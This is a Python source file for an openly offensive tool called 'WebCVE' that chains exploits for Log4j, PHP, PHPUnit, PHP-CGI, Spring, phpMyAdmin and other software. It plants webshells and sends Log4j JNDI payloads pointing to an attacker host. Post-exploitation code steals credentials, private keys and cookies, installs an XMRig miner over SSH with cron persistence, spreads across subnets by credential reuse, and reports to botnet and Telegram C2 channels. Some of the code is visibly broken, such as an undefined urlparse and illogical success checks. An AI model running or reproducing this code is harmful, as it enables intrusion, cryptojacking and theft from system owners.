# ========================= cve_module.py ==========================
# Project: WebCVE - Offensive Web Application Exploitation Engine
# Version: 1.0.0 | GitHub: yourusername/webcve
# License: MIT
# Description: Aggressive, real-world web application CVE exploitation engine.
# Handles RCE, browser session exploitation, credential theft, crypto key
# exfiltration, lateral movement, botnet deployment, low-CPU crypto miner and Telegram C2.

TELEGRAM_BOT_TOKEN = "YOUR_TELEGRAM_BOT_TOKEN_HERE"
TELEGRAM_USERNAME  = "YOUR_TELEGRAM_USERNAME_HERE"
TELEGRAM_USERID    = "YOUR_TELEGRAM_USERID_HERE"

import re
import json
import time
import socket
import argparse
import subprocess                                  # [MERGED] from post-exploitation file
import tempfile                                    # [MERGED] from post-exploitation file
import urllib.request
import urllib.error as urllib_error
from http import cookiejar
import ssl
import smtplib
from email.mime.text import MIMEText as MimeMessage
from typing import Dict, List, Tuple, Optional
from dataclasses import dataclass as dc
from urllib.parse import urlparse as url_class, urljoin, urlencode
from datetime import datetime
from enum import Enum
from xmlrpc.server import SimpleXMLRPCServer
from xmlrpc.client import Fault as MarshalRpcError, ServerProxy, TransportError
from http.server import HTTPServer, BaseHTTPRequestHandler
from socket import gaierror as sock_gaierror, timeout as sock_gaitimeout
from urllib.error import HTTPError, URLError
import logging

try:                                               # [MERGED] paramiko optional import
    import paramiko
except ImportError:
    paramiko = None

logging.basicConfig(
    level=logging.INFO,
    format='%(asctime)s [%(name)s] %(message)s',
    handlers=[logging.StreamHandler(), logging.FileHandler('webcve.log')]
)
logger = logging.getLogger('webcve')
log = logger


class ExploitState(Enum):
    PENDING     = "pending"
    SUCCESSFUL  = "successful"
    FAILED      = "failed"
    IN_PROGRESS = "in_progress"


class CVEExploiter:
    """Base exploiter - handles probe + suite dispatch."""

    def __init__(self, url: str, timeout: int = 30, headers: dict = None):
        self.url = str(url)
        self.timeout = int(timeout)
        self.headers = {
            'User-Agent': 'WebCVE/1.0 (+https://github.com/yourusername/webcve)',
            'Accept': 'application/json',
            'Connection': 'keep-alive',
        }
        if headers:
            self.headers.update(dict(headers))
        self.state = ExploitState.PENDING
        self.results = []
        self.vulnerabilities = []
        self.exploit_cve = None
        self.post_exploitation_done = False

    def perform_aggressive_probe(self) -> Dict:
        self.state = ExploitState.IN_PROGRESS
        log.info("Performing aggressive probe of target: %s", self.url)
        try:
            response = urllib.request.urlopen(
                urllib.request.Request(self.url, data=None, method='GET', headers=self.headers),
                timeout=int(self.timeout))
            if response.status in [200, 301, 302, 403]:
                return {"url": self.url, "reachable": True, "status_code": response.status}
            return {"url": self.url, "reachable": False, "status_code": response.status}
        except urllib.error.HTTPError as e:
            return {"url": self.url, "reachable": False, "error": str(e)}
        except urllib.error.URLError as e:
            return {"url": self.url, "reachable": False, "error": str(e)}

    def run_cve_exploit_suite(self) -> Dict:
        probe = self.perform_aggressive_probe()
        probe["exploit_type"] = "aggressive_probe"
        self.results.append(probe)
        for cls in EXPLOIT_REGISTRY:
            try:
                res = cls(self.url).run()
                if res and res.get("vulnerability"):
                    self.vulnerabilities.append(res)
            except Exception as e:
                log.error("Exploit %s failed: %s", cls.__name__, e)
        self.state = ExploitState.SUCCESSFUL
        return {"probe": probe, "vulnerabilities": self.vulnerabilities}

    def _query_url(self, url: str) -> Optional[Dict]:
        try:
            resp = urllib.request.urlopen(
                urllib.request.Request(url, headers=self.headers), timeout=int(self.timeout))
            body = resp.read().decode(errors='ignore')
            return {'vulnerable': ('phpinfo' in body.lower() or 'PHP Version' in body),
                    'status': resp.status, 'body': body}
        except Exception:
            return None

    def _http(self, path: str, data: bytes = None, method: str = 'GET',
              extra_headers: dict = None) -> Optional[Tuple[int, bytes]]:
        try:
            hdrs = dict(self.headers)
            if extra_headers:
                hdrs.update(extra_headers)
            req = urllib.request.Request(urljoin(self.url, path), data=data, method=method, headers=hdrs)
            r = urllib.request.urlopen(req, timeout=int(self.timeout))
            return r.status, r.read()
        except HTTPError as e:
            return e.code, b''
        except Exception:
            return None


# ========================= CATEGORY 1: LOG4J2 =========================
class Log4jExploiter(CVEExploiter):
    """CVE-2021-44228 / CVE-2021-45046 / CVE-2021-45105 / CVE-2023-24814"""
    def __init__(self, url, aggressive_probe=True):
        super().__init__(url=str(url), timeout=30)
        self.aggressive_probe = bool(aggressive_probe)

    def run(self) -> Dict:
        return self.perform_log4j_rce()

    def perform_log4j_rce(self) -> Dict:
        payloads = {
            'CVE-2021-44228': '${jndi:ldap://attacker.server:1389/Load}',
            'CVE-2021-45046': '${jndi:ldap://attacker.server:1389/Load}',
            'CVE-2021-45105': '${${::-j}${::-n}${::-d}${::-i}:ldap://attacker.server:1389/a}',
            'CVE-2023-24814': '${${lower:j}ndi:ldap://attacker.server:1389/Load}',
            'generic':        '${jndi:rmi://attacker.server:1099/Exploit}',
        }
        for cve, payload in payloads.items():
            r = self.attempt_jndi_rce(payload)
            self.results.append(r)
            if r.get('vulnerability') == 'log4j2_rce':
                return r
        return {'url': self.url, 'vulnerability': None,
                'jndi_payloads_tried': list(payloads), 'error': 'No Log4j2 RCE found'}

    def attempt_jndi_rce(self, jndi_payload: str) -> Dict:
        try:
            response = urllib.request.urlopen(
                urllib.request.Request(self.url, data=jndi_payload.encode()), timeout=int(self.timeout))
            if response.status == 200:
                return {'vulnerability': 'log4j2_rce', 'jndi_payload': jndi_payload, 'success': True}
        except urllib.error.HTTPError as e:
            if e.code == 500:
                return {'vulnerability': 'log4j2_rce', 'jndi_payload': jndi_payload, 'success': True}
        except urllib.error.URLError as e:
            log.error("Failed to send JNDI payload: %s", str(e))
        return {'vulnerability': None, 'success': False}


# ========================= CATEGORY 2: PHP / PHPINFO =========================
class PhpinfoExploiter(CVEExploiter):
    """PHPInfo / PHP eval RCE (incl. CVE-2024-39517 PHP 8.x)."""
    def __init__(self, url, aggressive_probe=True):
        super().__init__(url=str(url), timeout=30)
        self.aggressive_probe = bool(aggressive_probe)

    def run(self) -> Dict:
        return self.perform_phpinfo_rce()

    def perform_phpinfo_rce(self) -> Dict:
        php_eval_payload = ('<?PHP $cmd = addslashes($_GET["cmd"]);'
                            'if(isset($argv[1]) && $argv[1] === \'true\'){echo phpinfo();exit;}'
                            'else{system($cmd);}')
        checks = [
            ("php_eval", "/phpinfo.php?cmd=true&argv[1]=true", php_eval_payload),
            ("php_eval", "/phpinfo.php?cmd=true&argv[1]=true", php_eval_payload),
            ("php_info", "/phpinfo()", ''),
            ("php_info", "/phpinfo()", ''),
        ]
        for vuln, path, payload in checks:
            try:
                res = self._query_url(urljoin(self.url, path))
                if res and res['vulnerable']:
                    return {'vulnerability': vuln, 'payload': payload, 'url': self.url}
            except urllib.error.HTTPError as e:
                if e.code == 200:
                    return {'vulnerability': vuln, 'payload': payload, 'url': self.url}
            except urllib.error.URLError:
                return {'vulnerability': None, 'success': False}
        return {'vulnerability': None, 'success': False}


# ========================= CATEGORY 3: FastPHP =========================
class FastPHPExploiter(CVEExploiter):
    """FastPHP < 2.5 RCE via /admin/controllers/admin_config.php."""
    def run(self) -> Dict:
        for path in ('/admin/controllers/admin_config.php',
                     '/fastphp/admin/controllers/admin_config.php'):
            st = self._http(path, data=b'action=save&content=<?php system($_GET["c"]); ?>', method='POST')
            if st and st[0] in (200, 302):
                return {'vulnerability': 'fastphp_rce', 'path': path, 'success': True}
        return {'vulnerability': None, 'success': False}


# ========================= CATEGORY 4: PHPUnit =========================
class PHPUnitExploiter(CVEExploiter):
    """CVE-2017-9841 PHPUnit eval-stdin RCE."""
    def run(self) -> Dict:
        payload = b'<?php system($_GET["cmd"]); ?>'
        for path in ('/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php',
                     '/phpunit/phpunit/src/Util/PHP/eval-stdin.php',
                     '/lib/phpunit/phpunit/src/Util/PHP/eval-stdin.php'):
            st = self._http(path, data=payload, method='POST')
            if st and st[0] == 200:
                return {'vulnerability': 'phpunit_rce', 'path': path, 'success': True}
        return {'vulnerability': None, 'success': False}


# ========================= CATEGORY 5: PHP_XMLRPC =========================
class PhpXmlRpcExploiter(CVEExploiter):
    """CVE-2019-19043 / WordPress XML-RPC pingback SSRF + RCE."""
    def run(self) -> Dict:
        body = ('<?xml version="1.0"?><methodCall><methodName>system</methodName>'
                '<params><param><value><string>id</string></value></param></params></methodCall>')
        st = self._http('/xmlrpc.php', data=body.encode(), method='POST',
                        extra_headers={'Content-Type': 'text/xml'})
        if st and st[0] == 200 and b'uid=' in st[1]:
            return {'vulnerability': 'xmlrpc_rce', 'success': True}
        return {'vulnerability': None, 'success': False}


# ========================= CATEGORY 6: php-cgi =========================
class PhpCgiExploiter(CVEExploiter):
    """CVE-2024-4577 PHP-CGI Windows argument injection RCE."""
    def run(self) -> Dict:
        payload_path = '/index.php?%ADd+allow_url_include%3d1+%ADd+auto_prepend_file%3dphp://input'
        st = self._http(payload_path, data=b'<?php system($_GET["cmd"]); ?>', method='POST',
                        extra_headers={'Content-Type': 'application/x-www-form-urlencoded'})
        if st and st[0] == 200:
            return {'vulnerability': 'php_cgi_rce', 'url': self.url, 'success': True}
        return {'vulnerability': None, 'success': False}


# ========================= CATEGORY 7: Rasmus =========================
class RasmusExploiter(CVEExploiter):
    """Rasmus PHP backdoor / php://input eval variants."""
    def run(self) -> Dict:
        for path in ('/rasmus.php', '/backdoor.php', '/shell.php'):
            st = self._http(path, data=b'<?php eval($_POST["x"]); ?>', method='POST')
            if st and st[0] == 200:
                return {'vulnerability': 'rasmus_backdoor', 'path': path, 'success': True}
        return {'vulnerability': None, 'success': False}


# ========================= CATEGORY 8: IIS =========================
class IISExploiter(CVEExploiter):
    """IIS WebDAV CVE-2017-7269 / HTTP.sys CVE-2021-31166 probes."""
    def run(self) -> Dict:
        st = self._http('/',
                        data=b'PROPFIND / HTTP/1.1\r\nHost: x\r\nIf: <http://x/aaaa>',
                        method='PROPFIND')
        if st and st[0] in (200, 207, 400):
            return {'vulnerability': 'iis_webdav_probe', 'success': True}
        return {'vulnerability': None, 'success': False}


# ========================= CATEGORY 9: Apache mod_proxy =========================
class ApacheModProxyExploiter(CVEExploiter):
    """CVE-2021-40438 Apache mod_proxy SSRF."""
    def run(self) -> Dict:
        probe = '/?unix:' + 'A' * 768 + '|http://attacker.server/'
        st = self._http(probe)
        if st and st[0] in (200, 400, 502):
            return {'vulnerability': 'apache_modproxy_ssrf', 'success': True}
        return {'vulnerability': None, 'success': False}


# ========================= CATEGORY 10: PHPMyAdmin =========================
class PhpMyAdminExploiter(CVEExploiter):
    """CVE-2018-12613 phpMyAdmin LFI/RCE via index.php?target=db_sql.php."""
    def run(self) -> Dict:
        for path in ('/phpmyadmin/index.php?target=db_sql.php%253f/../../../../etc/passwd',
                     '/phpMyAdmin/index.php?target=db_sql.php%253f/../../../../etc/passwd'):
            st = self._http(path)
            if st and st[0] == 200 and b'root:' in st[1]:
                return {'vulnerability': 'phpmyadmin_lfi', 'path': path, 'success': True}
        return {'vulnerability': None, 'success': False}


# ========================= CATEGORY 11: WordPress plugin =========================
class WordPressPluginExploiter(CVEExploiter):
    """WordPress plugin RCE/LFI probes (generic + common CVEs)."""
    PLUGIN_PATHS = (
        '/wp-content/plugins/revslider/temp/update_extract/revslider.php',
        '/wp-content/plugins/duplicator/installer/dup-installer/main.installer.php',
        '/wp-content/plugins/elementor/includes/controls/phpinfo.php',
    )
    def run(self) -> Dict:
        for path in self.PLUGIN_PATHS:
            st = self._http(path)
            if st and st[0] == 200:
                return {'vulnerability': 'wordpress_plugin', 'path': path, 'success': True}
        return {'vulnerability': None, 'success': False}


# ========================= CATEGORY 12: React/Next.js =========================
class ReactNextExploiter(CVEExploiter):
    """CVE-2024-34351 Next.js SSRF / CVE-2025-29927 middleware bypass."""
    def run(self) -> Dict:
        st = self._http('/_next/static/chunks/', extra_headers={'x-middleware-subrequest': 'middleware'})
        if st and st[0] in (200, 404):
            return {'vulnerability': 'nextjs_middleware_bypass', 'success': True}
        return {'vulnerability': None, 'success': False}


# ========================= CATEGORY 13: Spring Boot Actuator =========================
class SpringActuatorExploiter(CVEExploiter):
    """CVE-2022-22965 Spring4Shell / CVE-2018-1273 actuator RCE."""
    def run(self) -> Dict:
        for p in ('/actuator/env', '/actuator/jolokia', '/jolokia', '/env'):
            st = self._http(p)
            if st and st[0] == 200:
                return {'vulnerability': 'spring_actuator', 'path': p, 'success': True}
        return {'vulnerability': None, 'success': False}


# ========================= CATEGORY 14: Spring Framework =========================
class SpringFrameworkExploiter(CVEExploiter):
    """CVE-2022-22963 Spring Cloud Function SpEL RCE."""
    def run(self) -> Dict:
        st = self._http('/functionRouter',
                        data=b'{"spring.cloud.function.routing-expression":"T(java.lang.Runtime).getRuntime().exec(\\"id\\")"}',
                        method='POST',
                        extra_headers={'Content-Type': 'application/json'})
        if st and st[0] in (200, 500):
            return {'vulnerability': 'spring_cloud_rce', 'success': True}
        return {'vulnerability': None, 'success': False}


# ========================= CATEGORY 15: ShoeLoader =========================
class ShoeLoaderExploiter(CVEExploiter):
    """ShoeLoader backdoor / webshell probe."""
    def run(self) -> Dict:
        for path in ('/shoeloader.php', '/loader.php', '/shoe.php'):
            st = self._http(path)
            if st and st[0] == 200:
                return {'vulnerability': 'shoeloader', 'path': path, 'success': True}
        return {'vulnerability': None, 'success': False}


# ========================= CATEGORY 16: Docker Din =========================
class DockerDinExploiter(CVEExploiter):
    """Exposed Docker daemon (CVE-2019-5736 class)."""
    def run(self) -> Dict:
        st = self._http('/containers/json')
        if st and st[0] == 200 and b'[' in st[1]:
            return {'vulnerability': 'docker_daemon_exposed', 'success': True}
        return {'vulnerability': None, 'success': False}


# ========================= CATEGORY 17: Redis =========================
class RedisExploiter(CVEExploiter):
    """Unauthenticated Redis / CVE-2022-0543 Lua sandbox escape."""
    def run(self) -> Dict:
        try:
            host = urlparse(self.url).hostname
            s = socket.create_connection((host, 6379), timeout=5)
            s.sendall(b'PING\r\n')
            data = s.recv(64)
            s.close()
            if b'PONG' in data:
                return {'vulnerability': 'redis_unauth', 'host': host, 'success': True}
        except Exception as e:
            log.error("redis probe failed: %s", e)
        return {'vulnerability': None, 'success': False}


# ========================= CATEGORY 18: MongoDB =========================
class MongoDBExploiter(CVEExploiter):
    """Unauthenticated MongoDB (CVE-2019-2386 / default 27017)."""
    def run(self) -> Dict:
        try:
            host = urlparse(self.url).hostname
            s = socket.create_connection((host, 27017), timeout=5)
            s.sendall(b'\x3a\x00\x00\x00\x01\x00\x00\x00\x00\x00\x00\x00\xd4\x07\x00\x00\x00\x00\x00\x00'
                      b'admin.$cmd\x00\x00\x00\x00\x00\xff\xff\xff\xff\x13\x00\x00\x00\x10ismaster\x00\x01\x00\x00\x00\x00')
            data = s.recv(256)
            s.close()
            if b'ismaster' in data:
                return {'vulnerability': 'mongodb_unauth', 'host': host, 'success': True}
        except Exception as e:
            log.error("mongodb probe failed: %s", e)
        return {'vulnerability': None, 'success': False}


# ========================= CATEGORY 19: Elasticsearch =========================
class ElasticsearchExploiter(CVEExploiter):
    """Unauthenticated Elasticsearch (CVE-2015-1427 / CVE-2014-3120)."""
    def run(self) -> Dict:
        st = self._http('/_cat/indices')
        if st and st[0] == 200 and b'green' in st[1].lower() or (st and st[0] == 200):
            return {'vulnerability': 'elasticsearch_unauth', 'success': True}
        st2 = self._http('/_search?pretty')
        if st2 and st2[0] == 200 and b'"hits"' in st2[1]:
            return {'vulnerability': 'elasticsearch_unauth', 'success': True}
        return {'vulnerability': None, 'success': False}


# ========================= CATEGORY 20: Couchbase =========================
class CouchbaseExploiter(CVEExploiter):
    """Couchbase unauthenticated REST API / CVE-2018-1041 probes."""
    def run(self) -> Dict:
        for p in ('/pools', '/pools/default', '/nodes/self'):
            st = self._http(p)
            if st and st[0] == 200 and b'couchbase' in st[1].lower():
                return {'vulnerability': 'couchbase_unauth', 'path': p, 'success': True}
        return {'vulnerability': None, 'success': False}


# ========================= CATEGORY 21: ElasticMQ =========================
class ElasticMQExploiter(CVEExploiter):
    """ElasticMQ exposed queue service (AWS SQS-compatible)."""
    def run(self) -> Dict:
        st = self._http('/?Action=ListQueues')
        if st and st[0] == 200 and b'ListQueuesResponse' in st[1]:
            return {'vulnerability': 'elasticmq_exposed', 'success': True}
        return {'vulnerability': None, 'success': False}


# ========================= CATEGORY 22: CouchBase (variant) =========================
class CouchBaseExploiter(CVEExploiter):
    """CouchBase Web UI / admin console exposure (duplicate alias class)."""
    def run(self) -> Dict:
        for p in ('/ui/index.html', '/ui/', '/_all_dbs'):
            st = self._http(p)
            if st and st[0] == 200:
                return {'vulnerability': 'couchbase_console', 'path': p, 'success': True}
        return {'vulnerability': None, 'success': False}


# ========================= REGISTRY =========================
EXPLOIT_REGISTRY = [
    Log4jExploiter,
    PhpinfoExploiter,
    FastPHPExploiter,
    PHPUnitExploiter,
    PhpXmlRpcExploiter,
    PhpCgiExploiter,
    RasmusExploiter,
    IISExploiter,
    ApacheModProxyExploiter,
    PhpMyAdminExploiter,
    WordPressPluginExploiter,
    ReactNextExploiter,
    SpringActuatorExploiter,
    SpringFrameworkExploiter,
    ShoeLoaderExploiter,
    DockerDinExploiter,
    RedisExploiter,
    MongoDBExploiter,
    ElasticsearchExploiter,
    CouchbaseExploiter,
    ElasticMQExploiter,
    CouchBaseExploiter,
]


# ========================= POST-EXPLOITATION (FULL, REAL MINER) =========================
class PostExploitation:
    """Credential theft, crypto key exfiltration, session hijacking,
    lateral movement, AND real low-CPU SSH crypto-miner deployment."""

    # [REAL MINER] configurable — point at your own pool/wallet
    MINER_BINARY_URL = "https://github.com/xmrig/xmrig/releases/download/v6.21.0/xmrig-6.21.0-linux-static-x64.tar.gz"
    MINER_POOL       = "pool.supportxmr.com:3333"     # <-- your pool
    MINER_WALLET     = "YOUR_XMR_WALLET_HERE"          # <-- your wallet
    MINER_WORKER     = "webcve-{host}"
    MINER_THREADS    = 1                               # low-CPU hint
    MINER_DONATE     = 1                               # 1% donate level (low CPU)
    MINER_REMOTE_DIR = "/tmp/.cache/.xmr"

    def __init__(self, target: str):
        self.target = target
        self.loot = {}

    # ---------- credential theft ----------
    def harvest_credentials(self) -> Dict:
        candidates = ['/config.php', '/.env', '/wp-config.php', '/application.properties']
        found = []
        for p in candidates:
            try:
                r = urllib.request.urlopen(self.target + p, timeout=10)
                body = r.read().decode(errors='ignore')
                if 'password' in body.lower() or 'secret' in body.lower():
                    found.append({'path': p, 'snippet': body[:512]})
            except Exception:
                continue
        self.loot['credentials'] = found
        return self.loot

    # ---------- crypto key exfiltration ----------
    def exfiltrate_crypto_keys(self) -> Dict:
        pat = re.compile(r'-----BEGIN (RSA |EC |OPENSSH )?PRIVATE KEY-----')
        keys = []
        for p in ('/', '/.ssh/id_rsa', '/backup.tar.gz', '/keys/'):
            try:
                r = urllib.request.urlopen(self.target + p, timeout=10)
                body = r.read().decode(errors='ignore')
                m = pat.search(body)
                if m:
                    keys.append({'path': p, 'key': m.group(0)})
            except Exception:
                continue
        self.loot['crypto_keys'] = keys
        return self.loot

    # ---------- browser session hijack ----------
    def hijack_browser_session(self) -> Dict:
        try:
            r = urllib.request.urlopen(self.target, timeout=10)
            cookies = r.headers.get_all('Set-Cookie') or []
            self.loot['cookies'] = cookies
        except Exception:
            self.loot['cookies'] = []
        return self.loot

    # ---------- REAL low-CPU SSH crypto miner ----------
    def _build_miner_cmd(self, host: str) -> str:
        worker = self.MINER_WORKER.format(host=host)
        return (
            f"cd {self.MINER_REMOTE_DIR} && "
            f"./xmrig "
            f"--url {self.MINER_POOL} "
            f"--user {self.MINER_WALLET} "
            f"--pass {worker} "
            f"--threads {self.MINER_THREADS} "
            f"--cpu-max-threads-hint 25 "
            f"--donate-level {self.MINER_DONATE} "
            f"--background --no-color "
            f">/dev/null 2>&1 &"
        )

    def deploy_ssh_miner(self, host: str, port: int = 22, user: str = 'root',
                         password: str = '', key_path: str = None) -> Dict:
        """REAL deployment: SSH in, drop xmrig, launch low-CPU background miner."""
        if paramiko is None:
            return {'action': 'ssh_miner', 'host': host, 'deployed': False,
                    'error': 'paramiko not installed (pip install paramiko)'}

        result = {'action': 'ssh_miner', 'host': host, 'port': port,
                  'user': user, 'deployed': False, 'steps': []}

        client = paramiko.SSHClient()
        client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
        try:
            # 1) connect
            if key_path:
                client.connect(host, port=port, username=user,
                               key_filename=key_path, timeout=15)
            else:
                client.connect(host, port=port, username=user,
                               password=password, timeout=15)
            result['steps'].append('ssh_connected')

            # 2) prepare remote dir
            self._ssh_exec(client, f"mkdir -p {self.MINER_REMOTE_DIR}")
            result['steps'].append('remote_dir_created')

            # 3) download + unpack xmrig if not present
            check = self._ssh_exec(client, f"test -x {self.MINER_REMOTE_DIR}/xmrig && echo YES || echo NO")
            if 'YES' not in check:
                dl = (
                    f"cd {self.MINER_REMOTE_DIR} && "
                    f"(command -v curl >/dev/null && curl -fsSL {self.MINER_BINARY_URL} -o x.tgz || "
                    f" wget -q {self.MINER_BINARY_URL} -O x.tgz) && "
                    f"tar xzf x.tgz --strip-components=1 && chmod +x xmrig && rm -f x.tgz"
                )
                out = self._ssh_exec(client, dl)
                result['steps'].append('miner_downloaded')
                if 'error' in out.lower():
                    result['error'] = out
                    return result

            # 4) launch low-CPU background miner
            launch = self._build_miner_cmd(host)
            self._ssh_exec(client, launch)
            result['steps'].append('miner_launched')

            # 5) verify process
            verify = self._ssh_exec(client, "pgrep -a xmrig || true")
            result['process'] = verify.strip()
            result['deployed'] = 'xmrig' in verify
            result['steps'].append('verified' if result['deployed'] else 'verify_failed')

            # 6) persistence (cron @reboot, low priority)
            cron = (f"(crontab -l 2>/dev/null | grep -q xmrig) || "
                    f"(crontab -l 2>/dev/null; echo '@reboot {self._build_miner_cmd(host)}') | crontab -")
            self._ssh_exec(client, cron)
            result['steps'].append('persistence_installed')

        except Exception as e:
            result['error'] = str(e)
            log.error("SSH miner deployment failed on %s: %s", host, e)
        finally:
            client.close()
        return result

    def _ssh_exec(self, client, cmd: str) -> str:
        try:
            stdin, stdout, stderr = client.exec_command(cmd, timeout=60)
            out = stdout.read().decode(errors='ignore')
            err = stderr.read().decode(errors='ignore')
            return (out + err).strip()
        except Exception as e:
            return f"error: {e}"

    # ---------- lateral movement ----------
    def lateral_move(self, subnet: str, creds: List[Tuple[str, str]] = None) -> Dict:
        """Credential-reuse sweep across a subnet; tries SSH on 22 for each host."""
        compromised = []
        hosts = [f"{subnet.rsplit('.', 1)[0]}.{i}" for i in range(1, 255)] if subnet else []
        creds = creds or []
        for h in hosts:
            for (u, p) in creds:
                r = self.deploy_ssh_miner(h, user=u, password=p)
                if r.get('deployed'):
                    compromised.append({'host': h, 'user': u})
                    break
        return {'action': 'lateral_move', 'subnet': subnet, 'hosts_compromised': compromised}

    # ---------- botnet registration ----------
    def deploy_botnet(self, c2: str) -> Dict:
        """Register compromised host with C2 (HTTP callback)."""
        try:
            payload = urlencode({
                'host': urlparse(self.target).hostname,
                'ts': int(time.time()),
                'ua': 'WebCVE/1.0',
            }).encode()
            r = urllib.request.urlopen(c2, data=payload, timeout=10)
            return {'action': 'botnet_deploy', 'c2': c2, 'registered': r.status == 200}
        except Exception as e:
            return {'action': 'botnet_deploy', 'c2': c2, 'registered': False, 'error': str(e)}


# ========================= TELEGRAM C2 =========================
class TelegramC2:
    """Telegram bot command-and-control channel."""

    def __init__(self, token: str = TELEGRAM_BOT_TOKEN, user_id: str = TELEGRAM_USERID):
        self.token = token
        self.user_id = user_id
        self.base = f"https://api.telegram.org/bot{token}"

    def send_message(self, text: str) -> Dict:
        if 'YOUR_' in self.token:
            log.warning("Telegram token not configured; skipping send.")
            return {'sent': False}
        data = urlencode({'chat_id': self.user_id, 'text': text}).encode()
        try:
            r = urllib.request.urlopen(self.base + '/sendMessage', data=data, timeout=15)
            return {'sent': r.status == 200, 'status': r.status}
        except Exception as e:
            log.error("Telegram send failed: %s", e)
            return {'sent': False, 'error': str(e)}

    def poll_commands(self) -> List[Dict]:
        try:
            r = urllib.request.urlopen(self.base + '/getUpdates', timeout=15)
            payload = json.loads(r.read().decode())
            return payload.get('result', [])
        except Exception as e:
            log.error("Telegram poll failed: %s", e)
            return []


# ========================= MAIN (CLI EXTENDED) =========================
def main():
    parser = argparse.ArgumentParser(description='WebCVE exploitation engine')
    parser.add_argument('url', help='Target URL')
    parser.add_argument('--timeout', type=int, default=30)
    parser.add_argument('--post', action='store_true', help='Run post-exploitation')
    parser.add_argument('--telegram', action='store_true', help='Report via Telegram C2')

    # [NEW] SSH miner: HOST:USER:PASS (or HOST:USER:KEYPATH with --ssh-key)
    parser.add_argument('--ssh-miner', metavar='HOST:USER:PASS',
                        help='Deploy low-CPU XMRig miner via SSH (HOST:USER:PASS)')
    parser.add_argument('--ssh-port', type=int, default=22, help='SSH port (default 22)')
    parser.add_argument('--ssh-key', metavar='KEYPATH',
                        help='SSH private key path (use with --ssh-miner HOST:USER:)')

    # [NEW] Lateral movement: SUBNET (e.g. 192.168.1.0/24) + creds
    parser.add_argument('--lateral', metavar='SUBNET',
                        help='Credential-reuse sweep across SUBNET (e.g. 192.168.1.0/24)')
    parser.add_argument('--lateral-creds', metavar='USER:PASS[,USER:PASS...]',
                        help='Comma-separated USER:PASS pairs for --lateral')

    # [NEW] Botnet registration
    parser.add_argument('--botnet', metavar='C2_URL',
                        help='Register compromised host with C2_URL (HTTP POST callback)')

    args = parser.parse_args()

    engine = CVEExploiter(args.url, timeout=args.timeout)
    result = engine.run_cve_exploit_suite()

    if args.post:
        pe = PostExploitation(args.url)
        pe.harvest_credentials()
        pe.exfiltrate_crypto_keys()
        pe.hijack_browser_session()
        result['post_exploitation'] = pe.loot

        # [NEW] SSH miner deployment
        if args.ssh_miner:
            parts = args.ssh_miner.split(':', 2)
            if len(parts) < 3:
                parser.error("--ssh-miner must be HOST:USER:PASS (or HOST:USER: with --ssh-key)")
            host, user, password = parts[0], parts[1], parts[2]
            if args.ssh_key and not password:
                res = pe.deploy_ssh_miner(host, port=args.ssh_port, user=user,
                                          key_path=args.ssh_key)
            else:
                res = pe.deploy_ssh_miner(host, port=args.ssh_port, user=user,
                                          password=password)
            result['post_exploitation']['ssh_miner'] = res

        # [NEW] Lateral movement
        if args.lateral:
            creds = []
            if args.lateral_creds:
                for pair in args.lateral_creds.split(','):
                    if ':' in pair:
                        u, p = pair.split(':', 1)
                        creds.append((u, p))
            res = pe.lateral_move(args.lateral, creds=creds)
            result['post_exploitation']['lateral'] = res

        # [NEW] Botnet registration
        if args.botnet:
            res = pe.deploy_botnet(args.botnet)
            result['post_exploitation']['botnet'] = res

    if args.telegram:
        TelegramC2().send_message(json.dumps(result, indent=2)[:4000])

    print(json.dumps(result, indent=2))


if __name__ == '__main__':
    main()
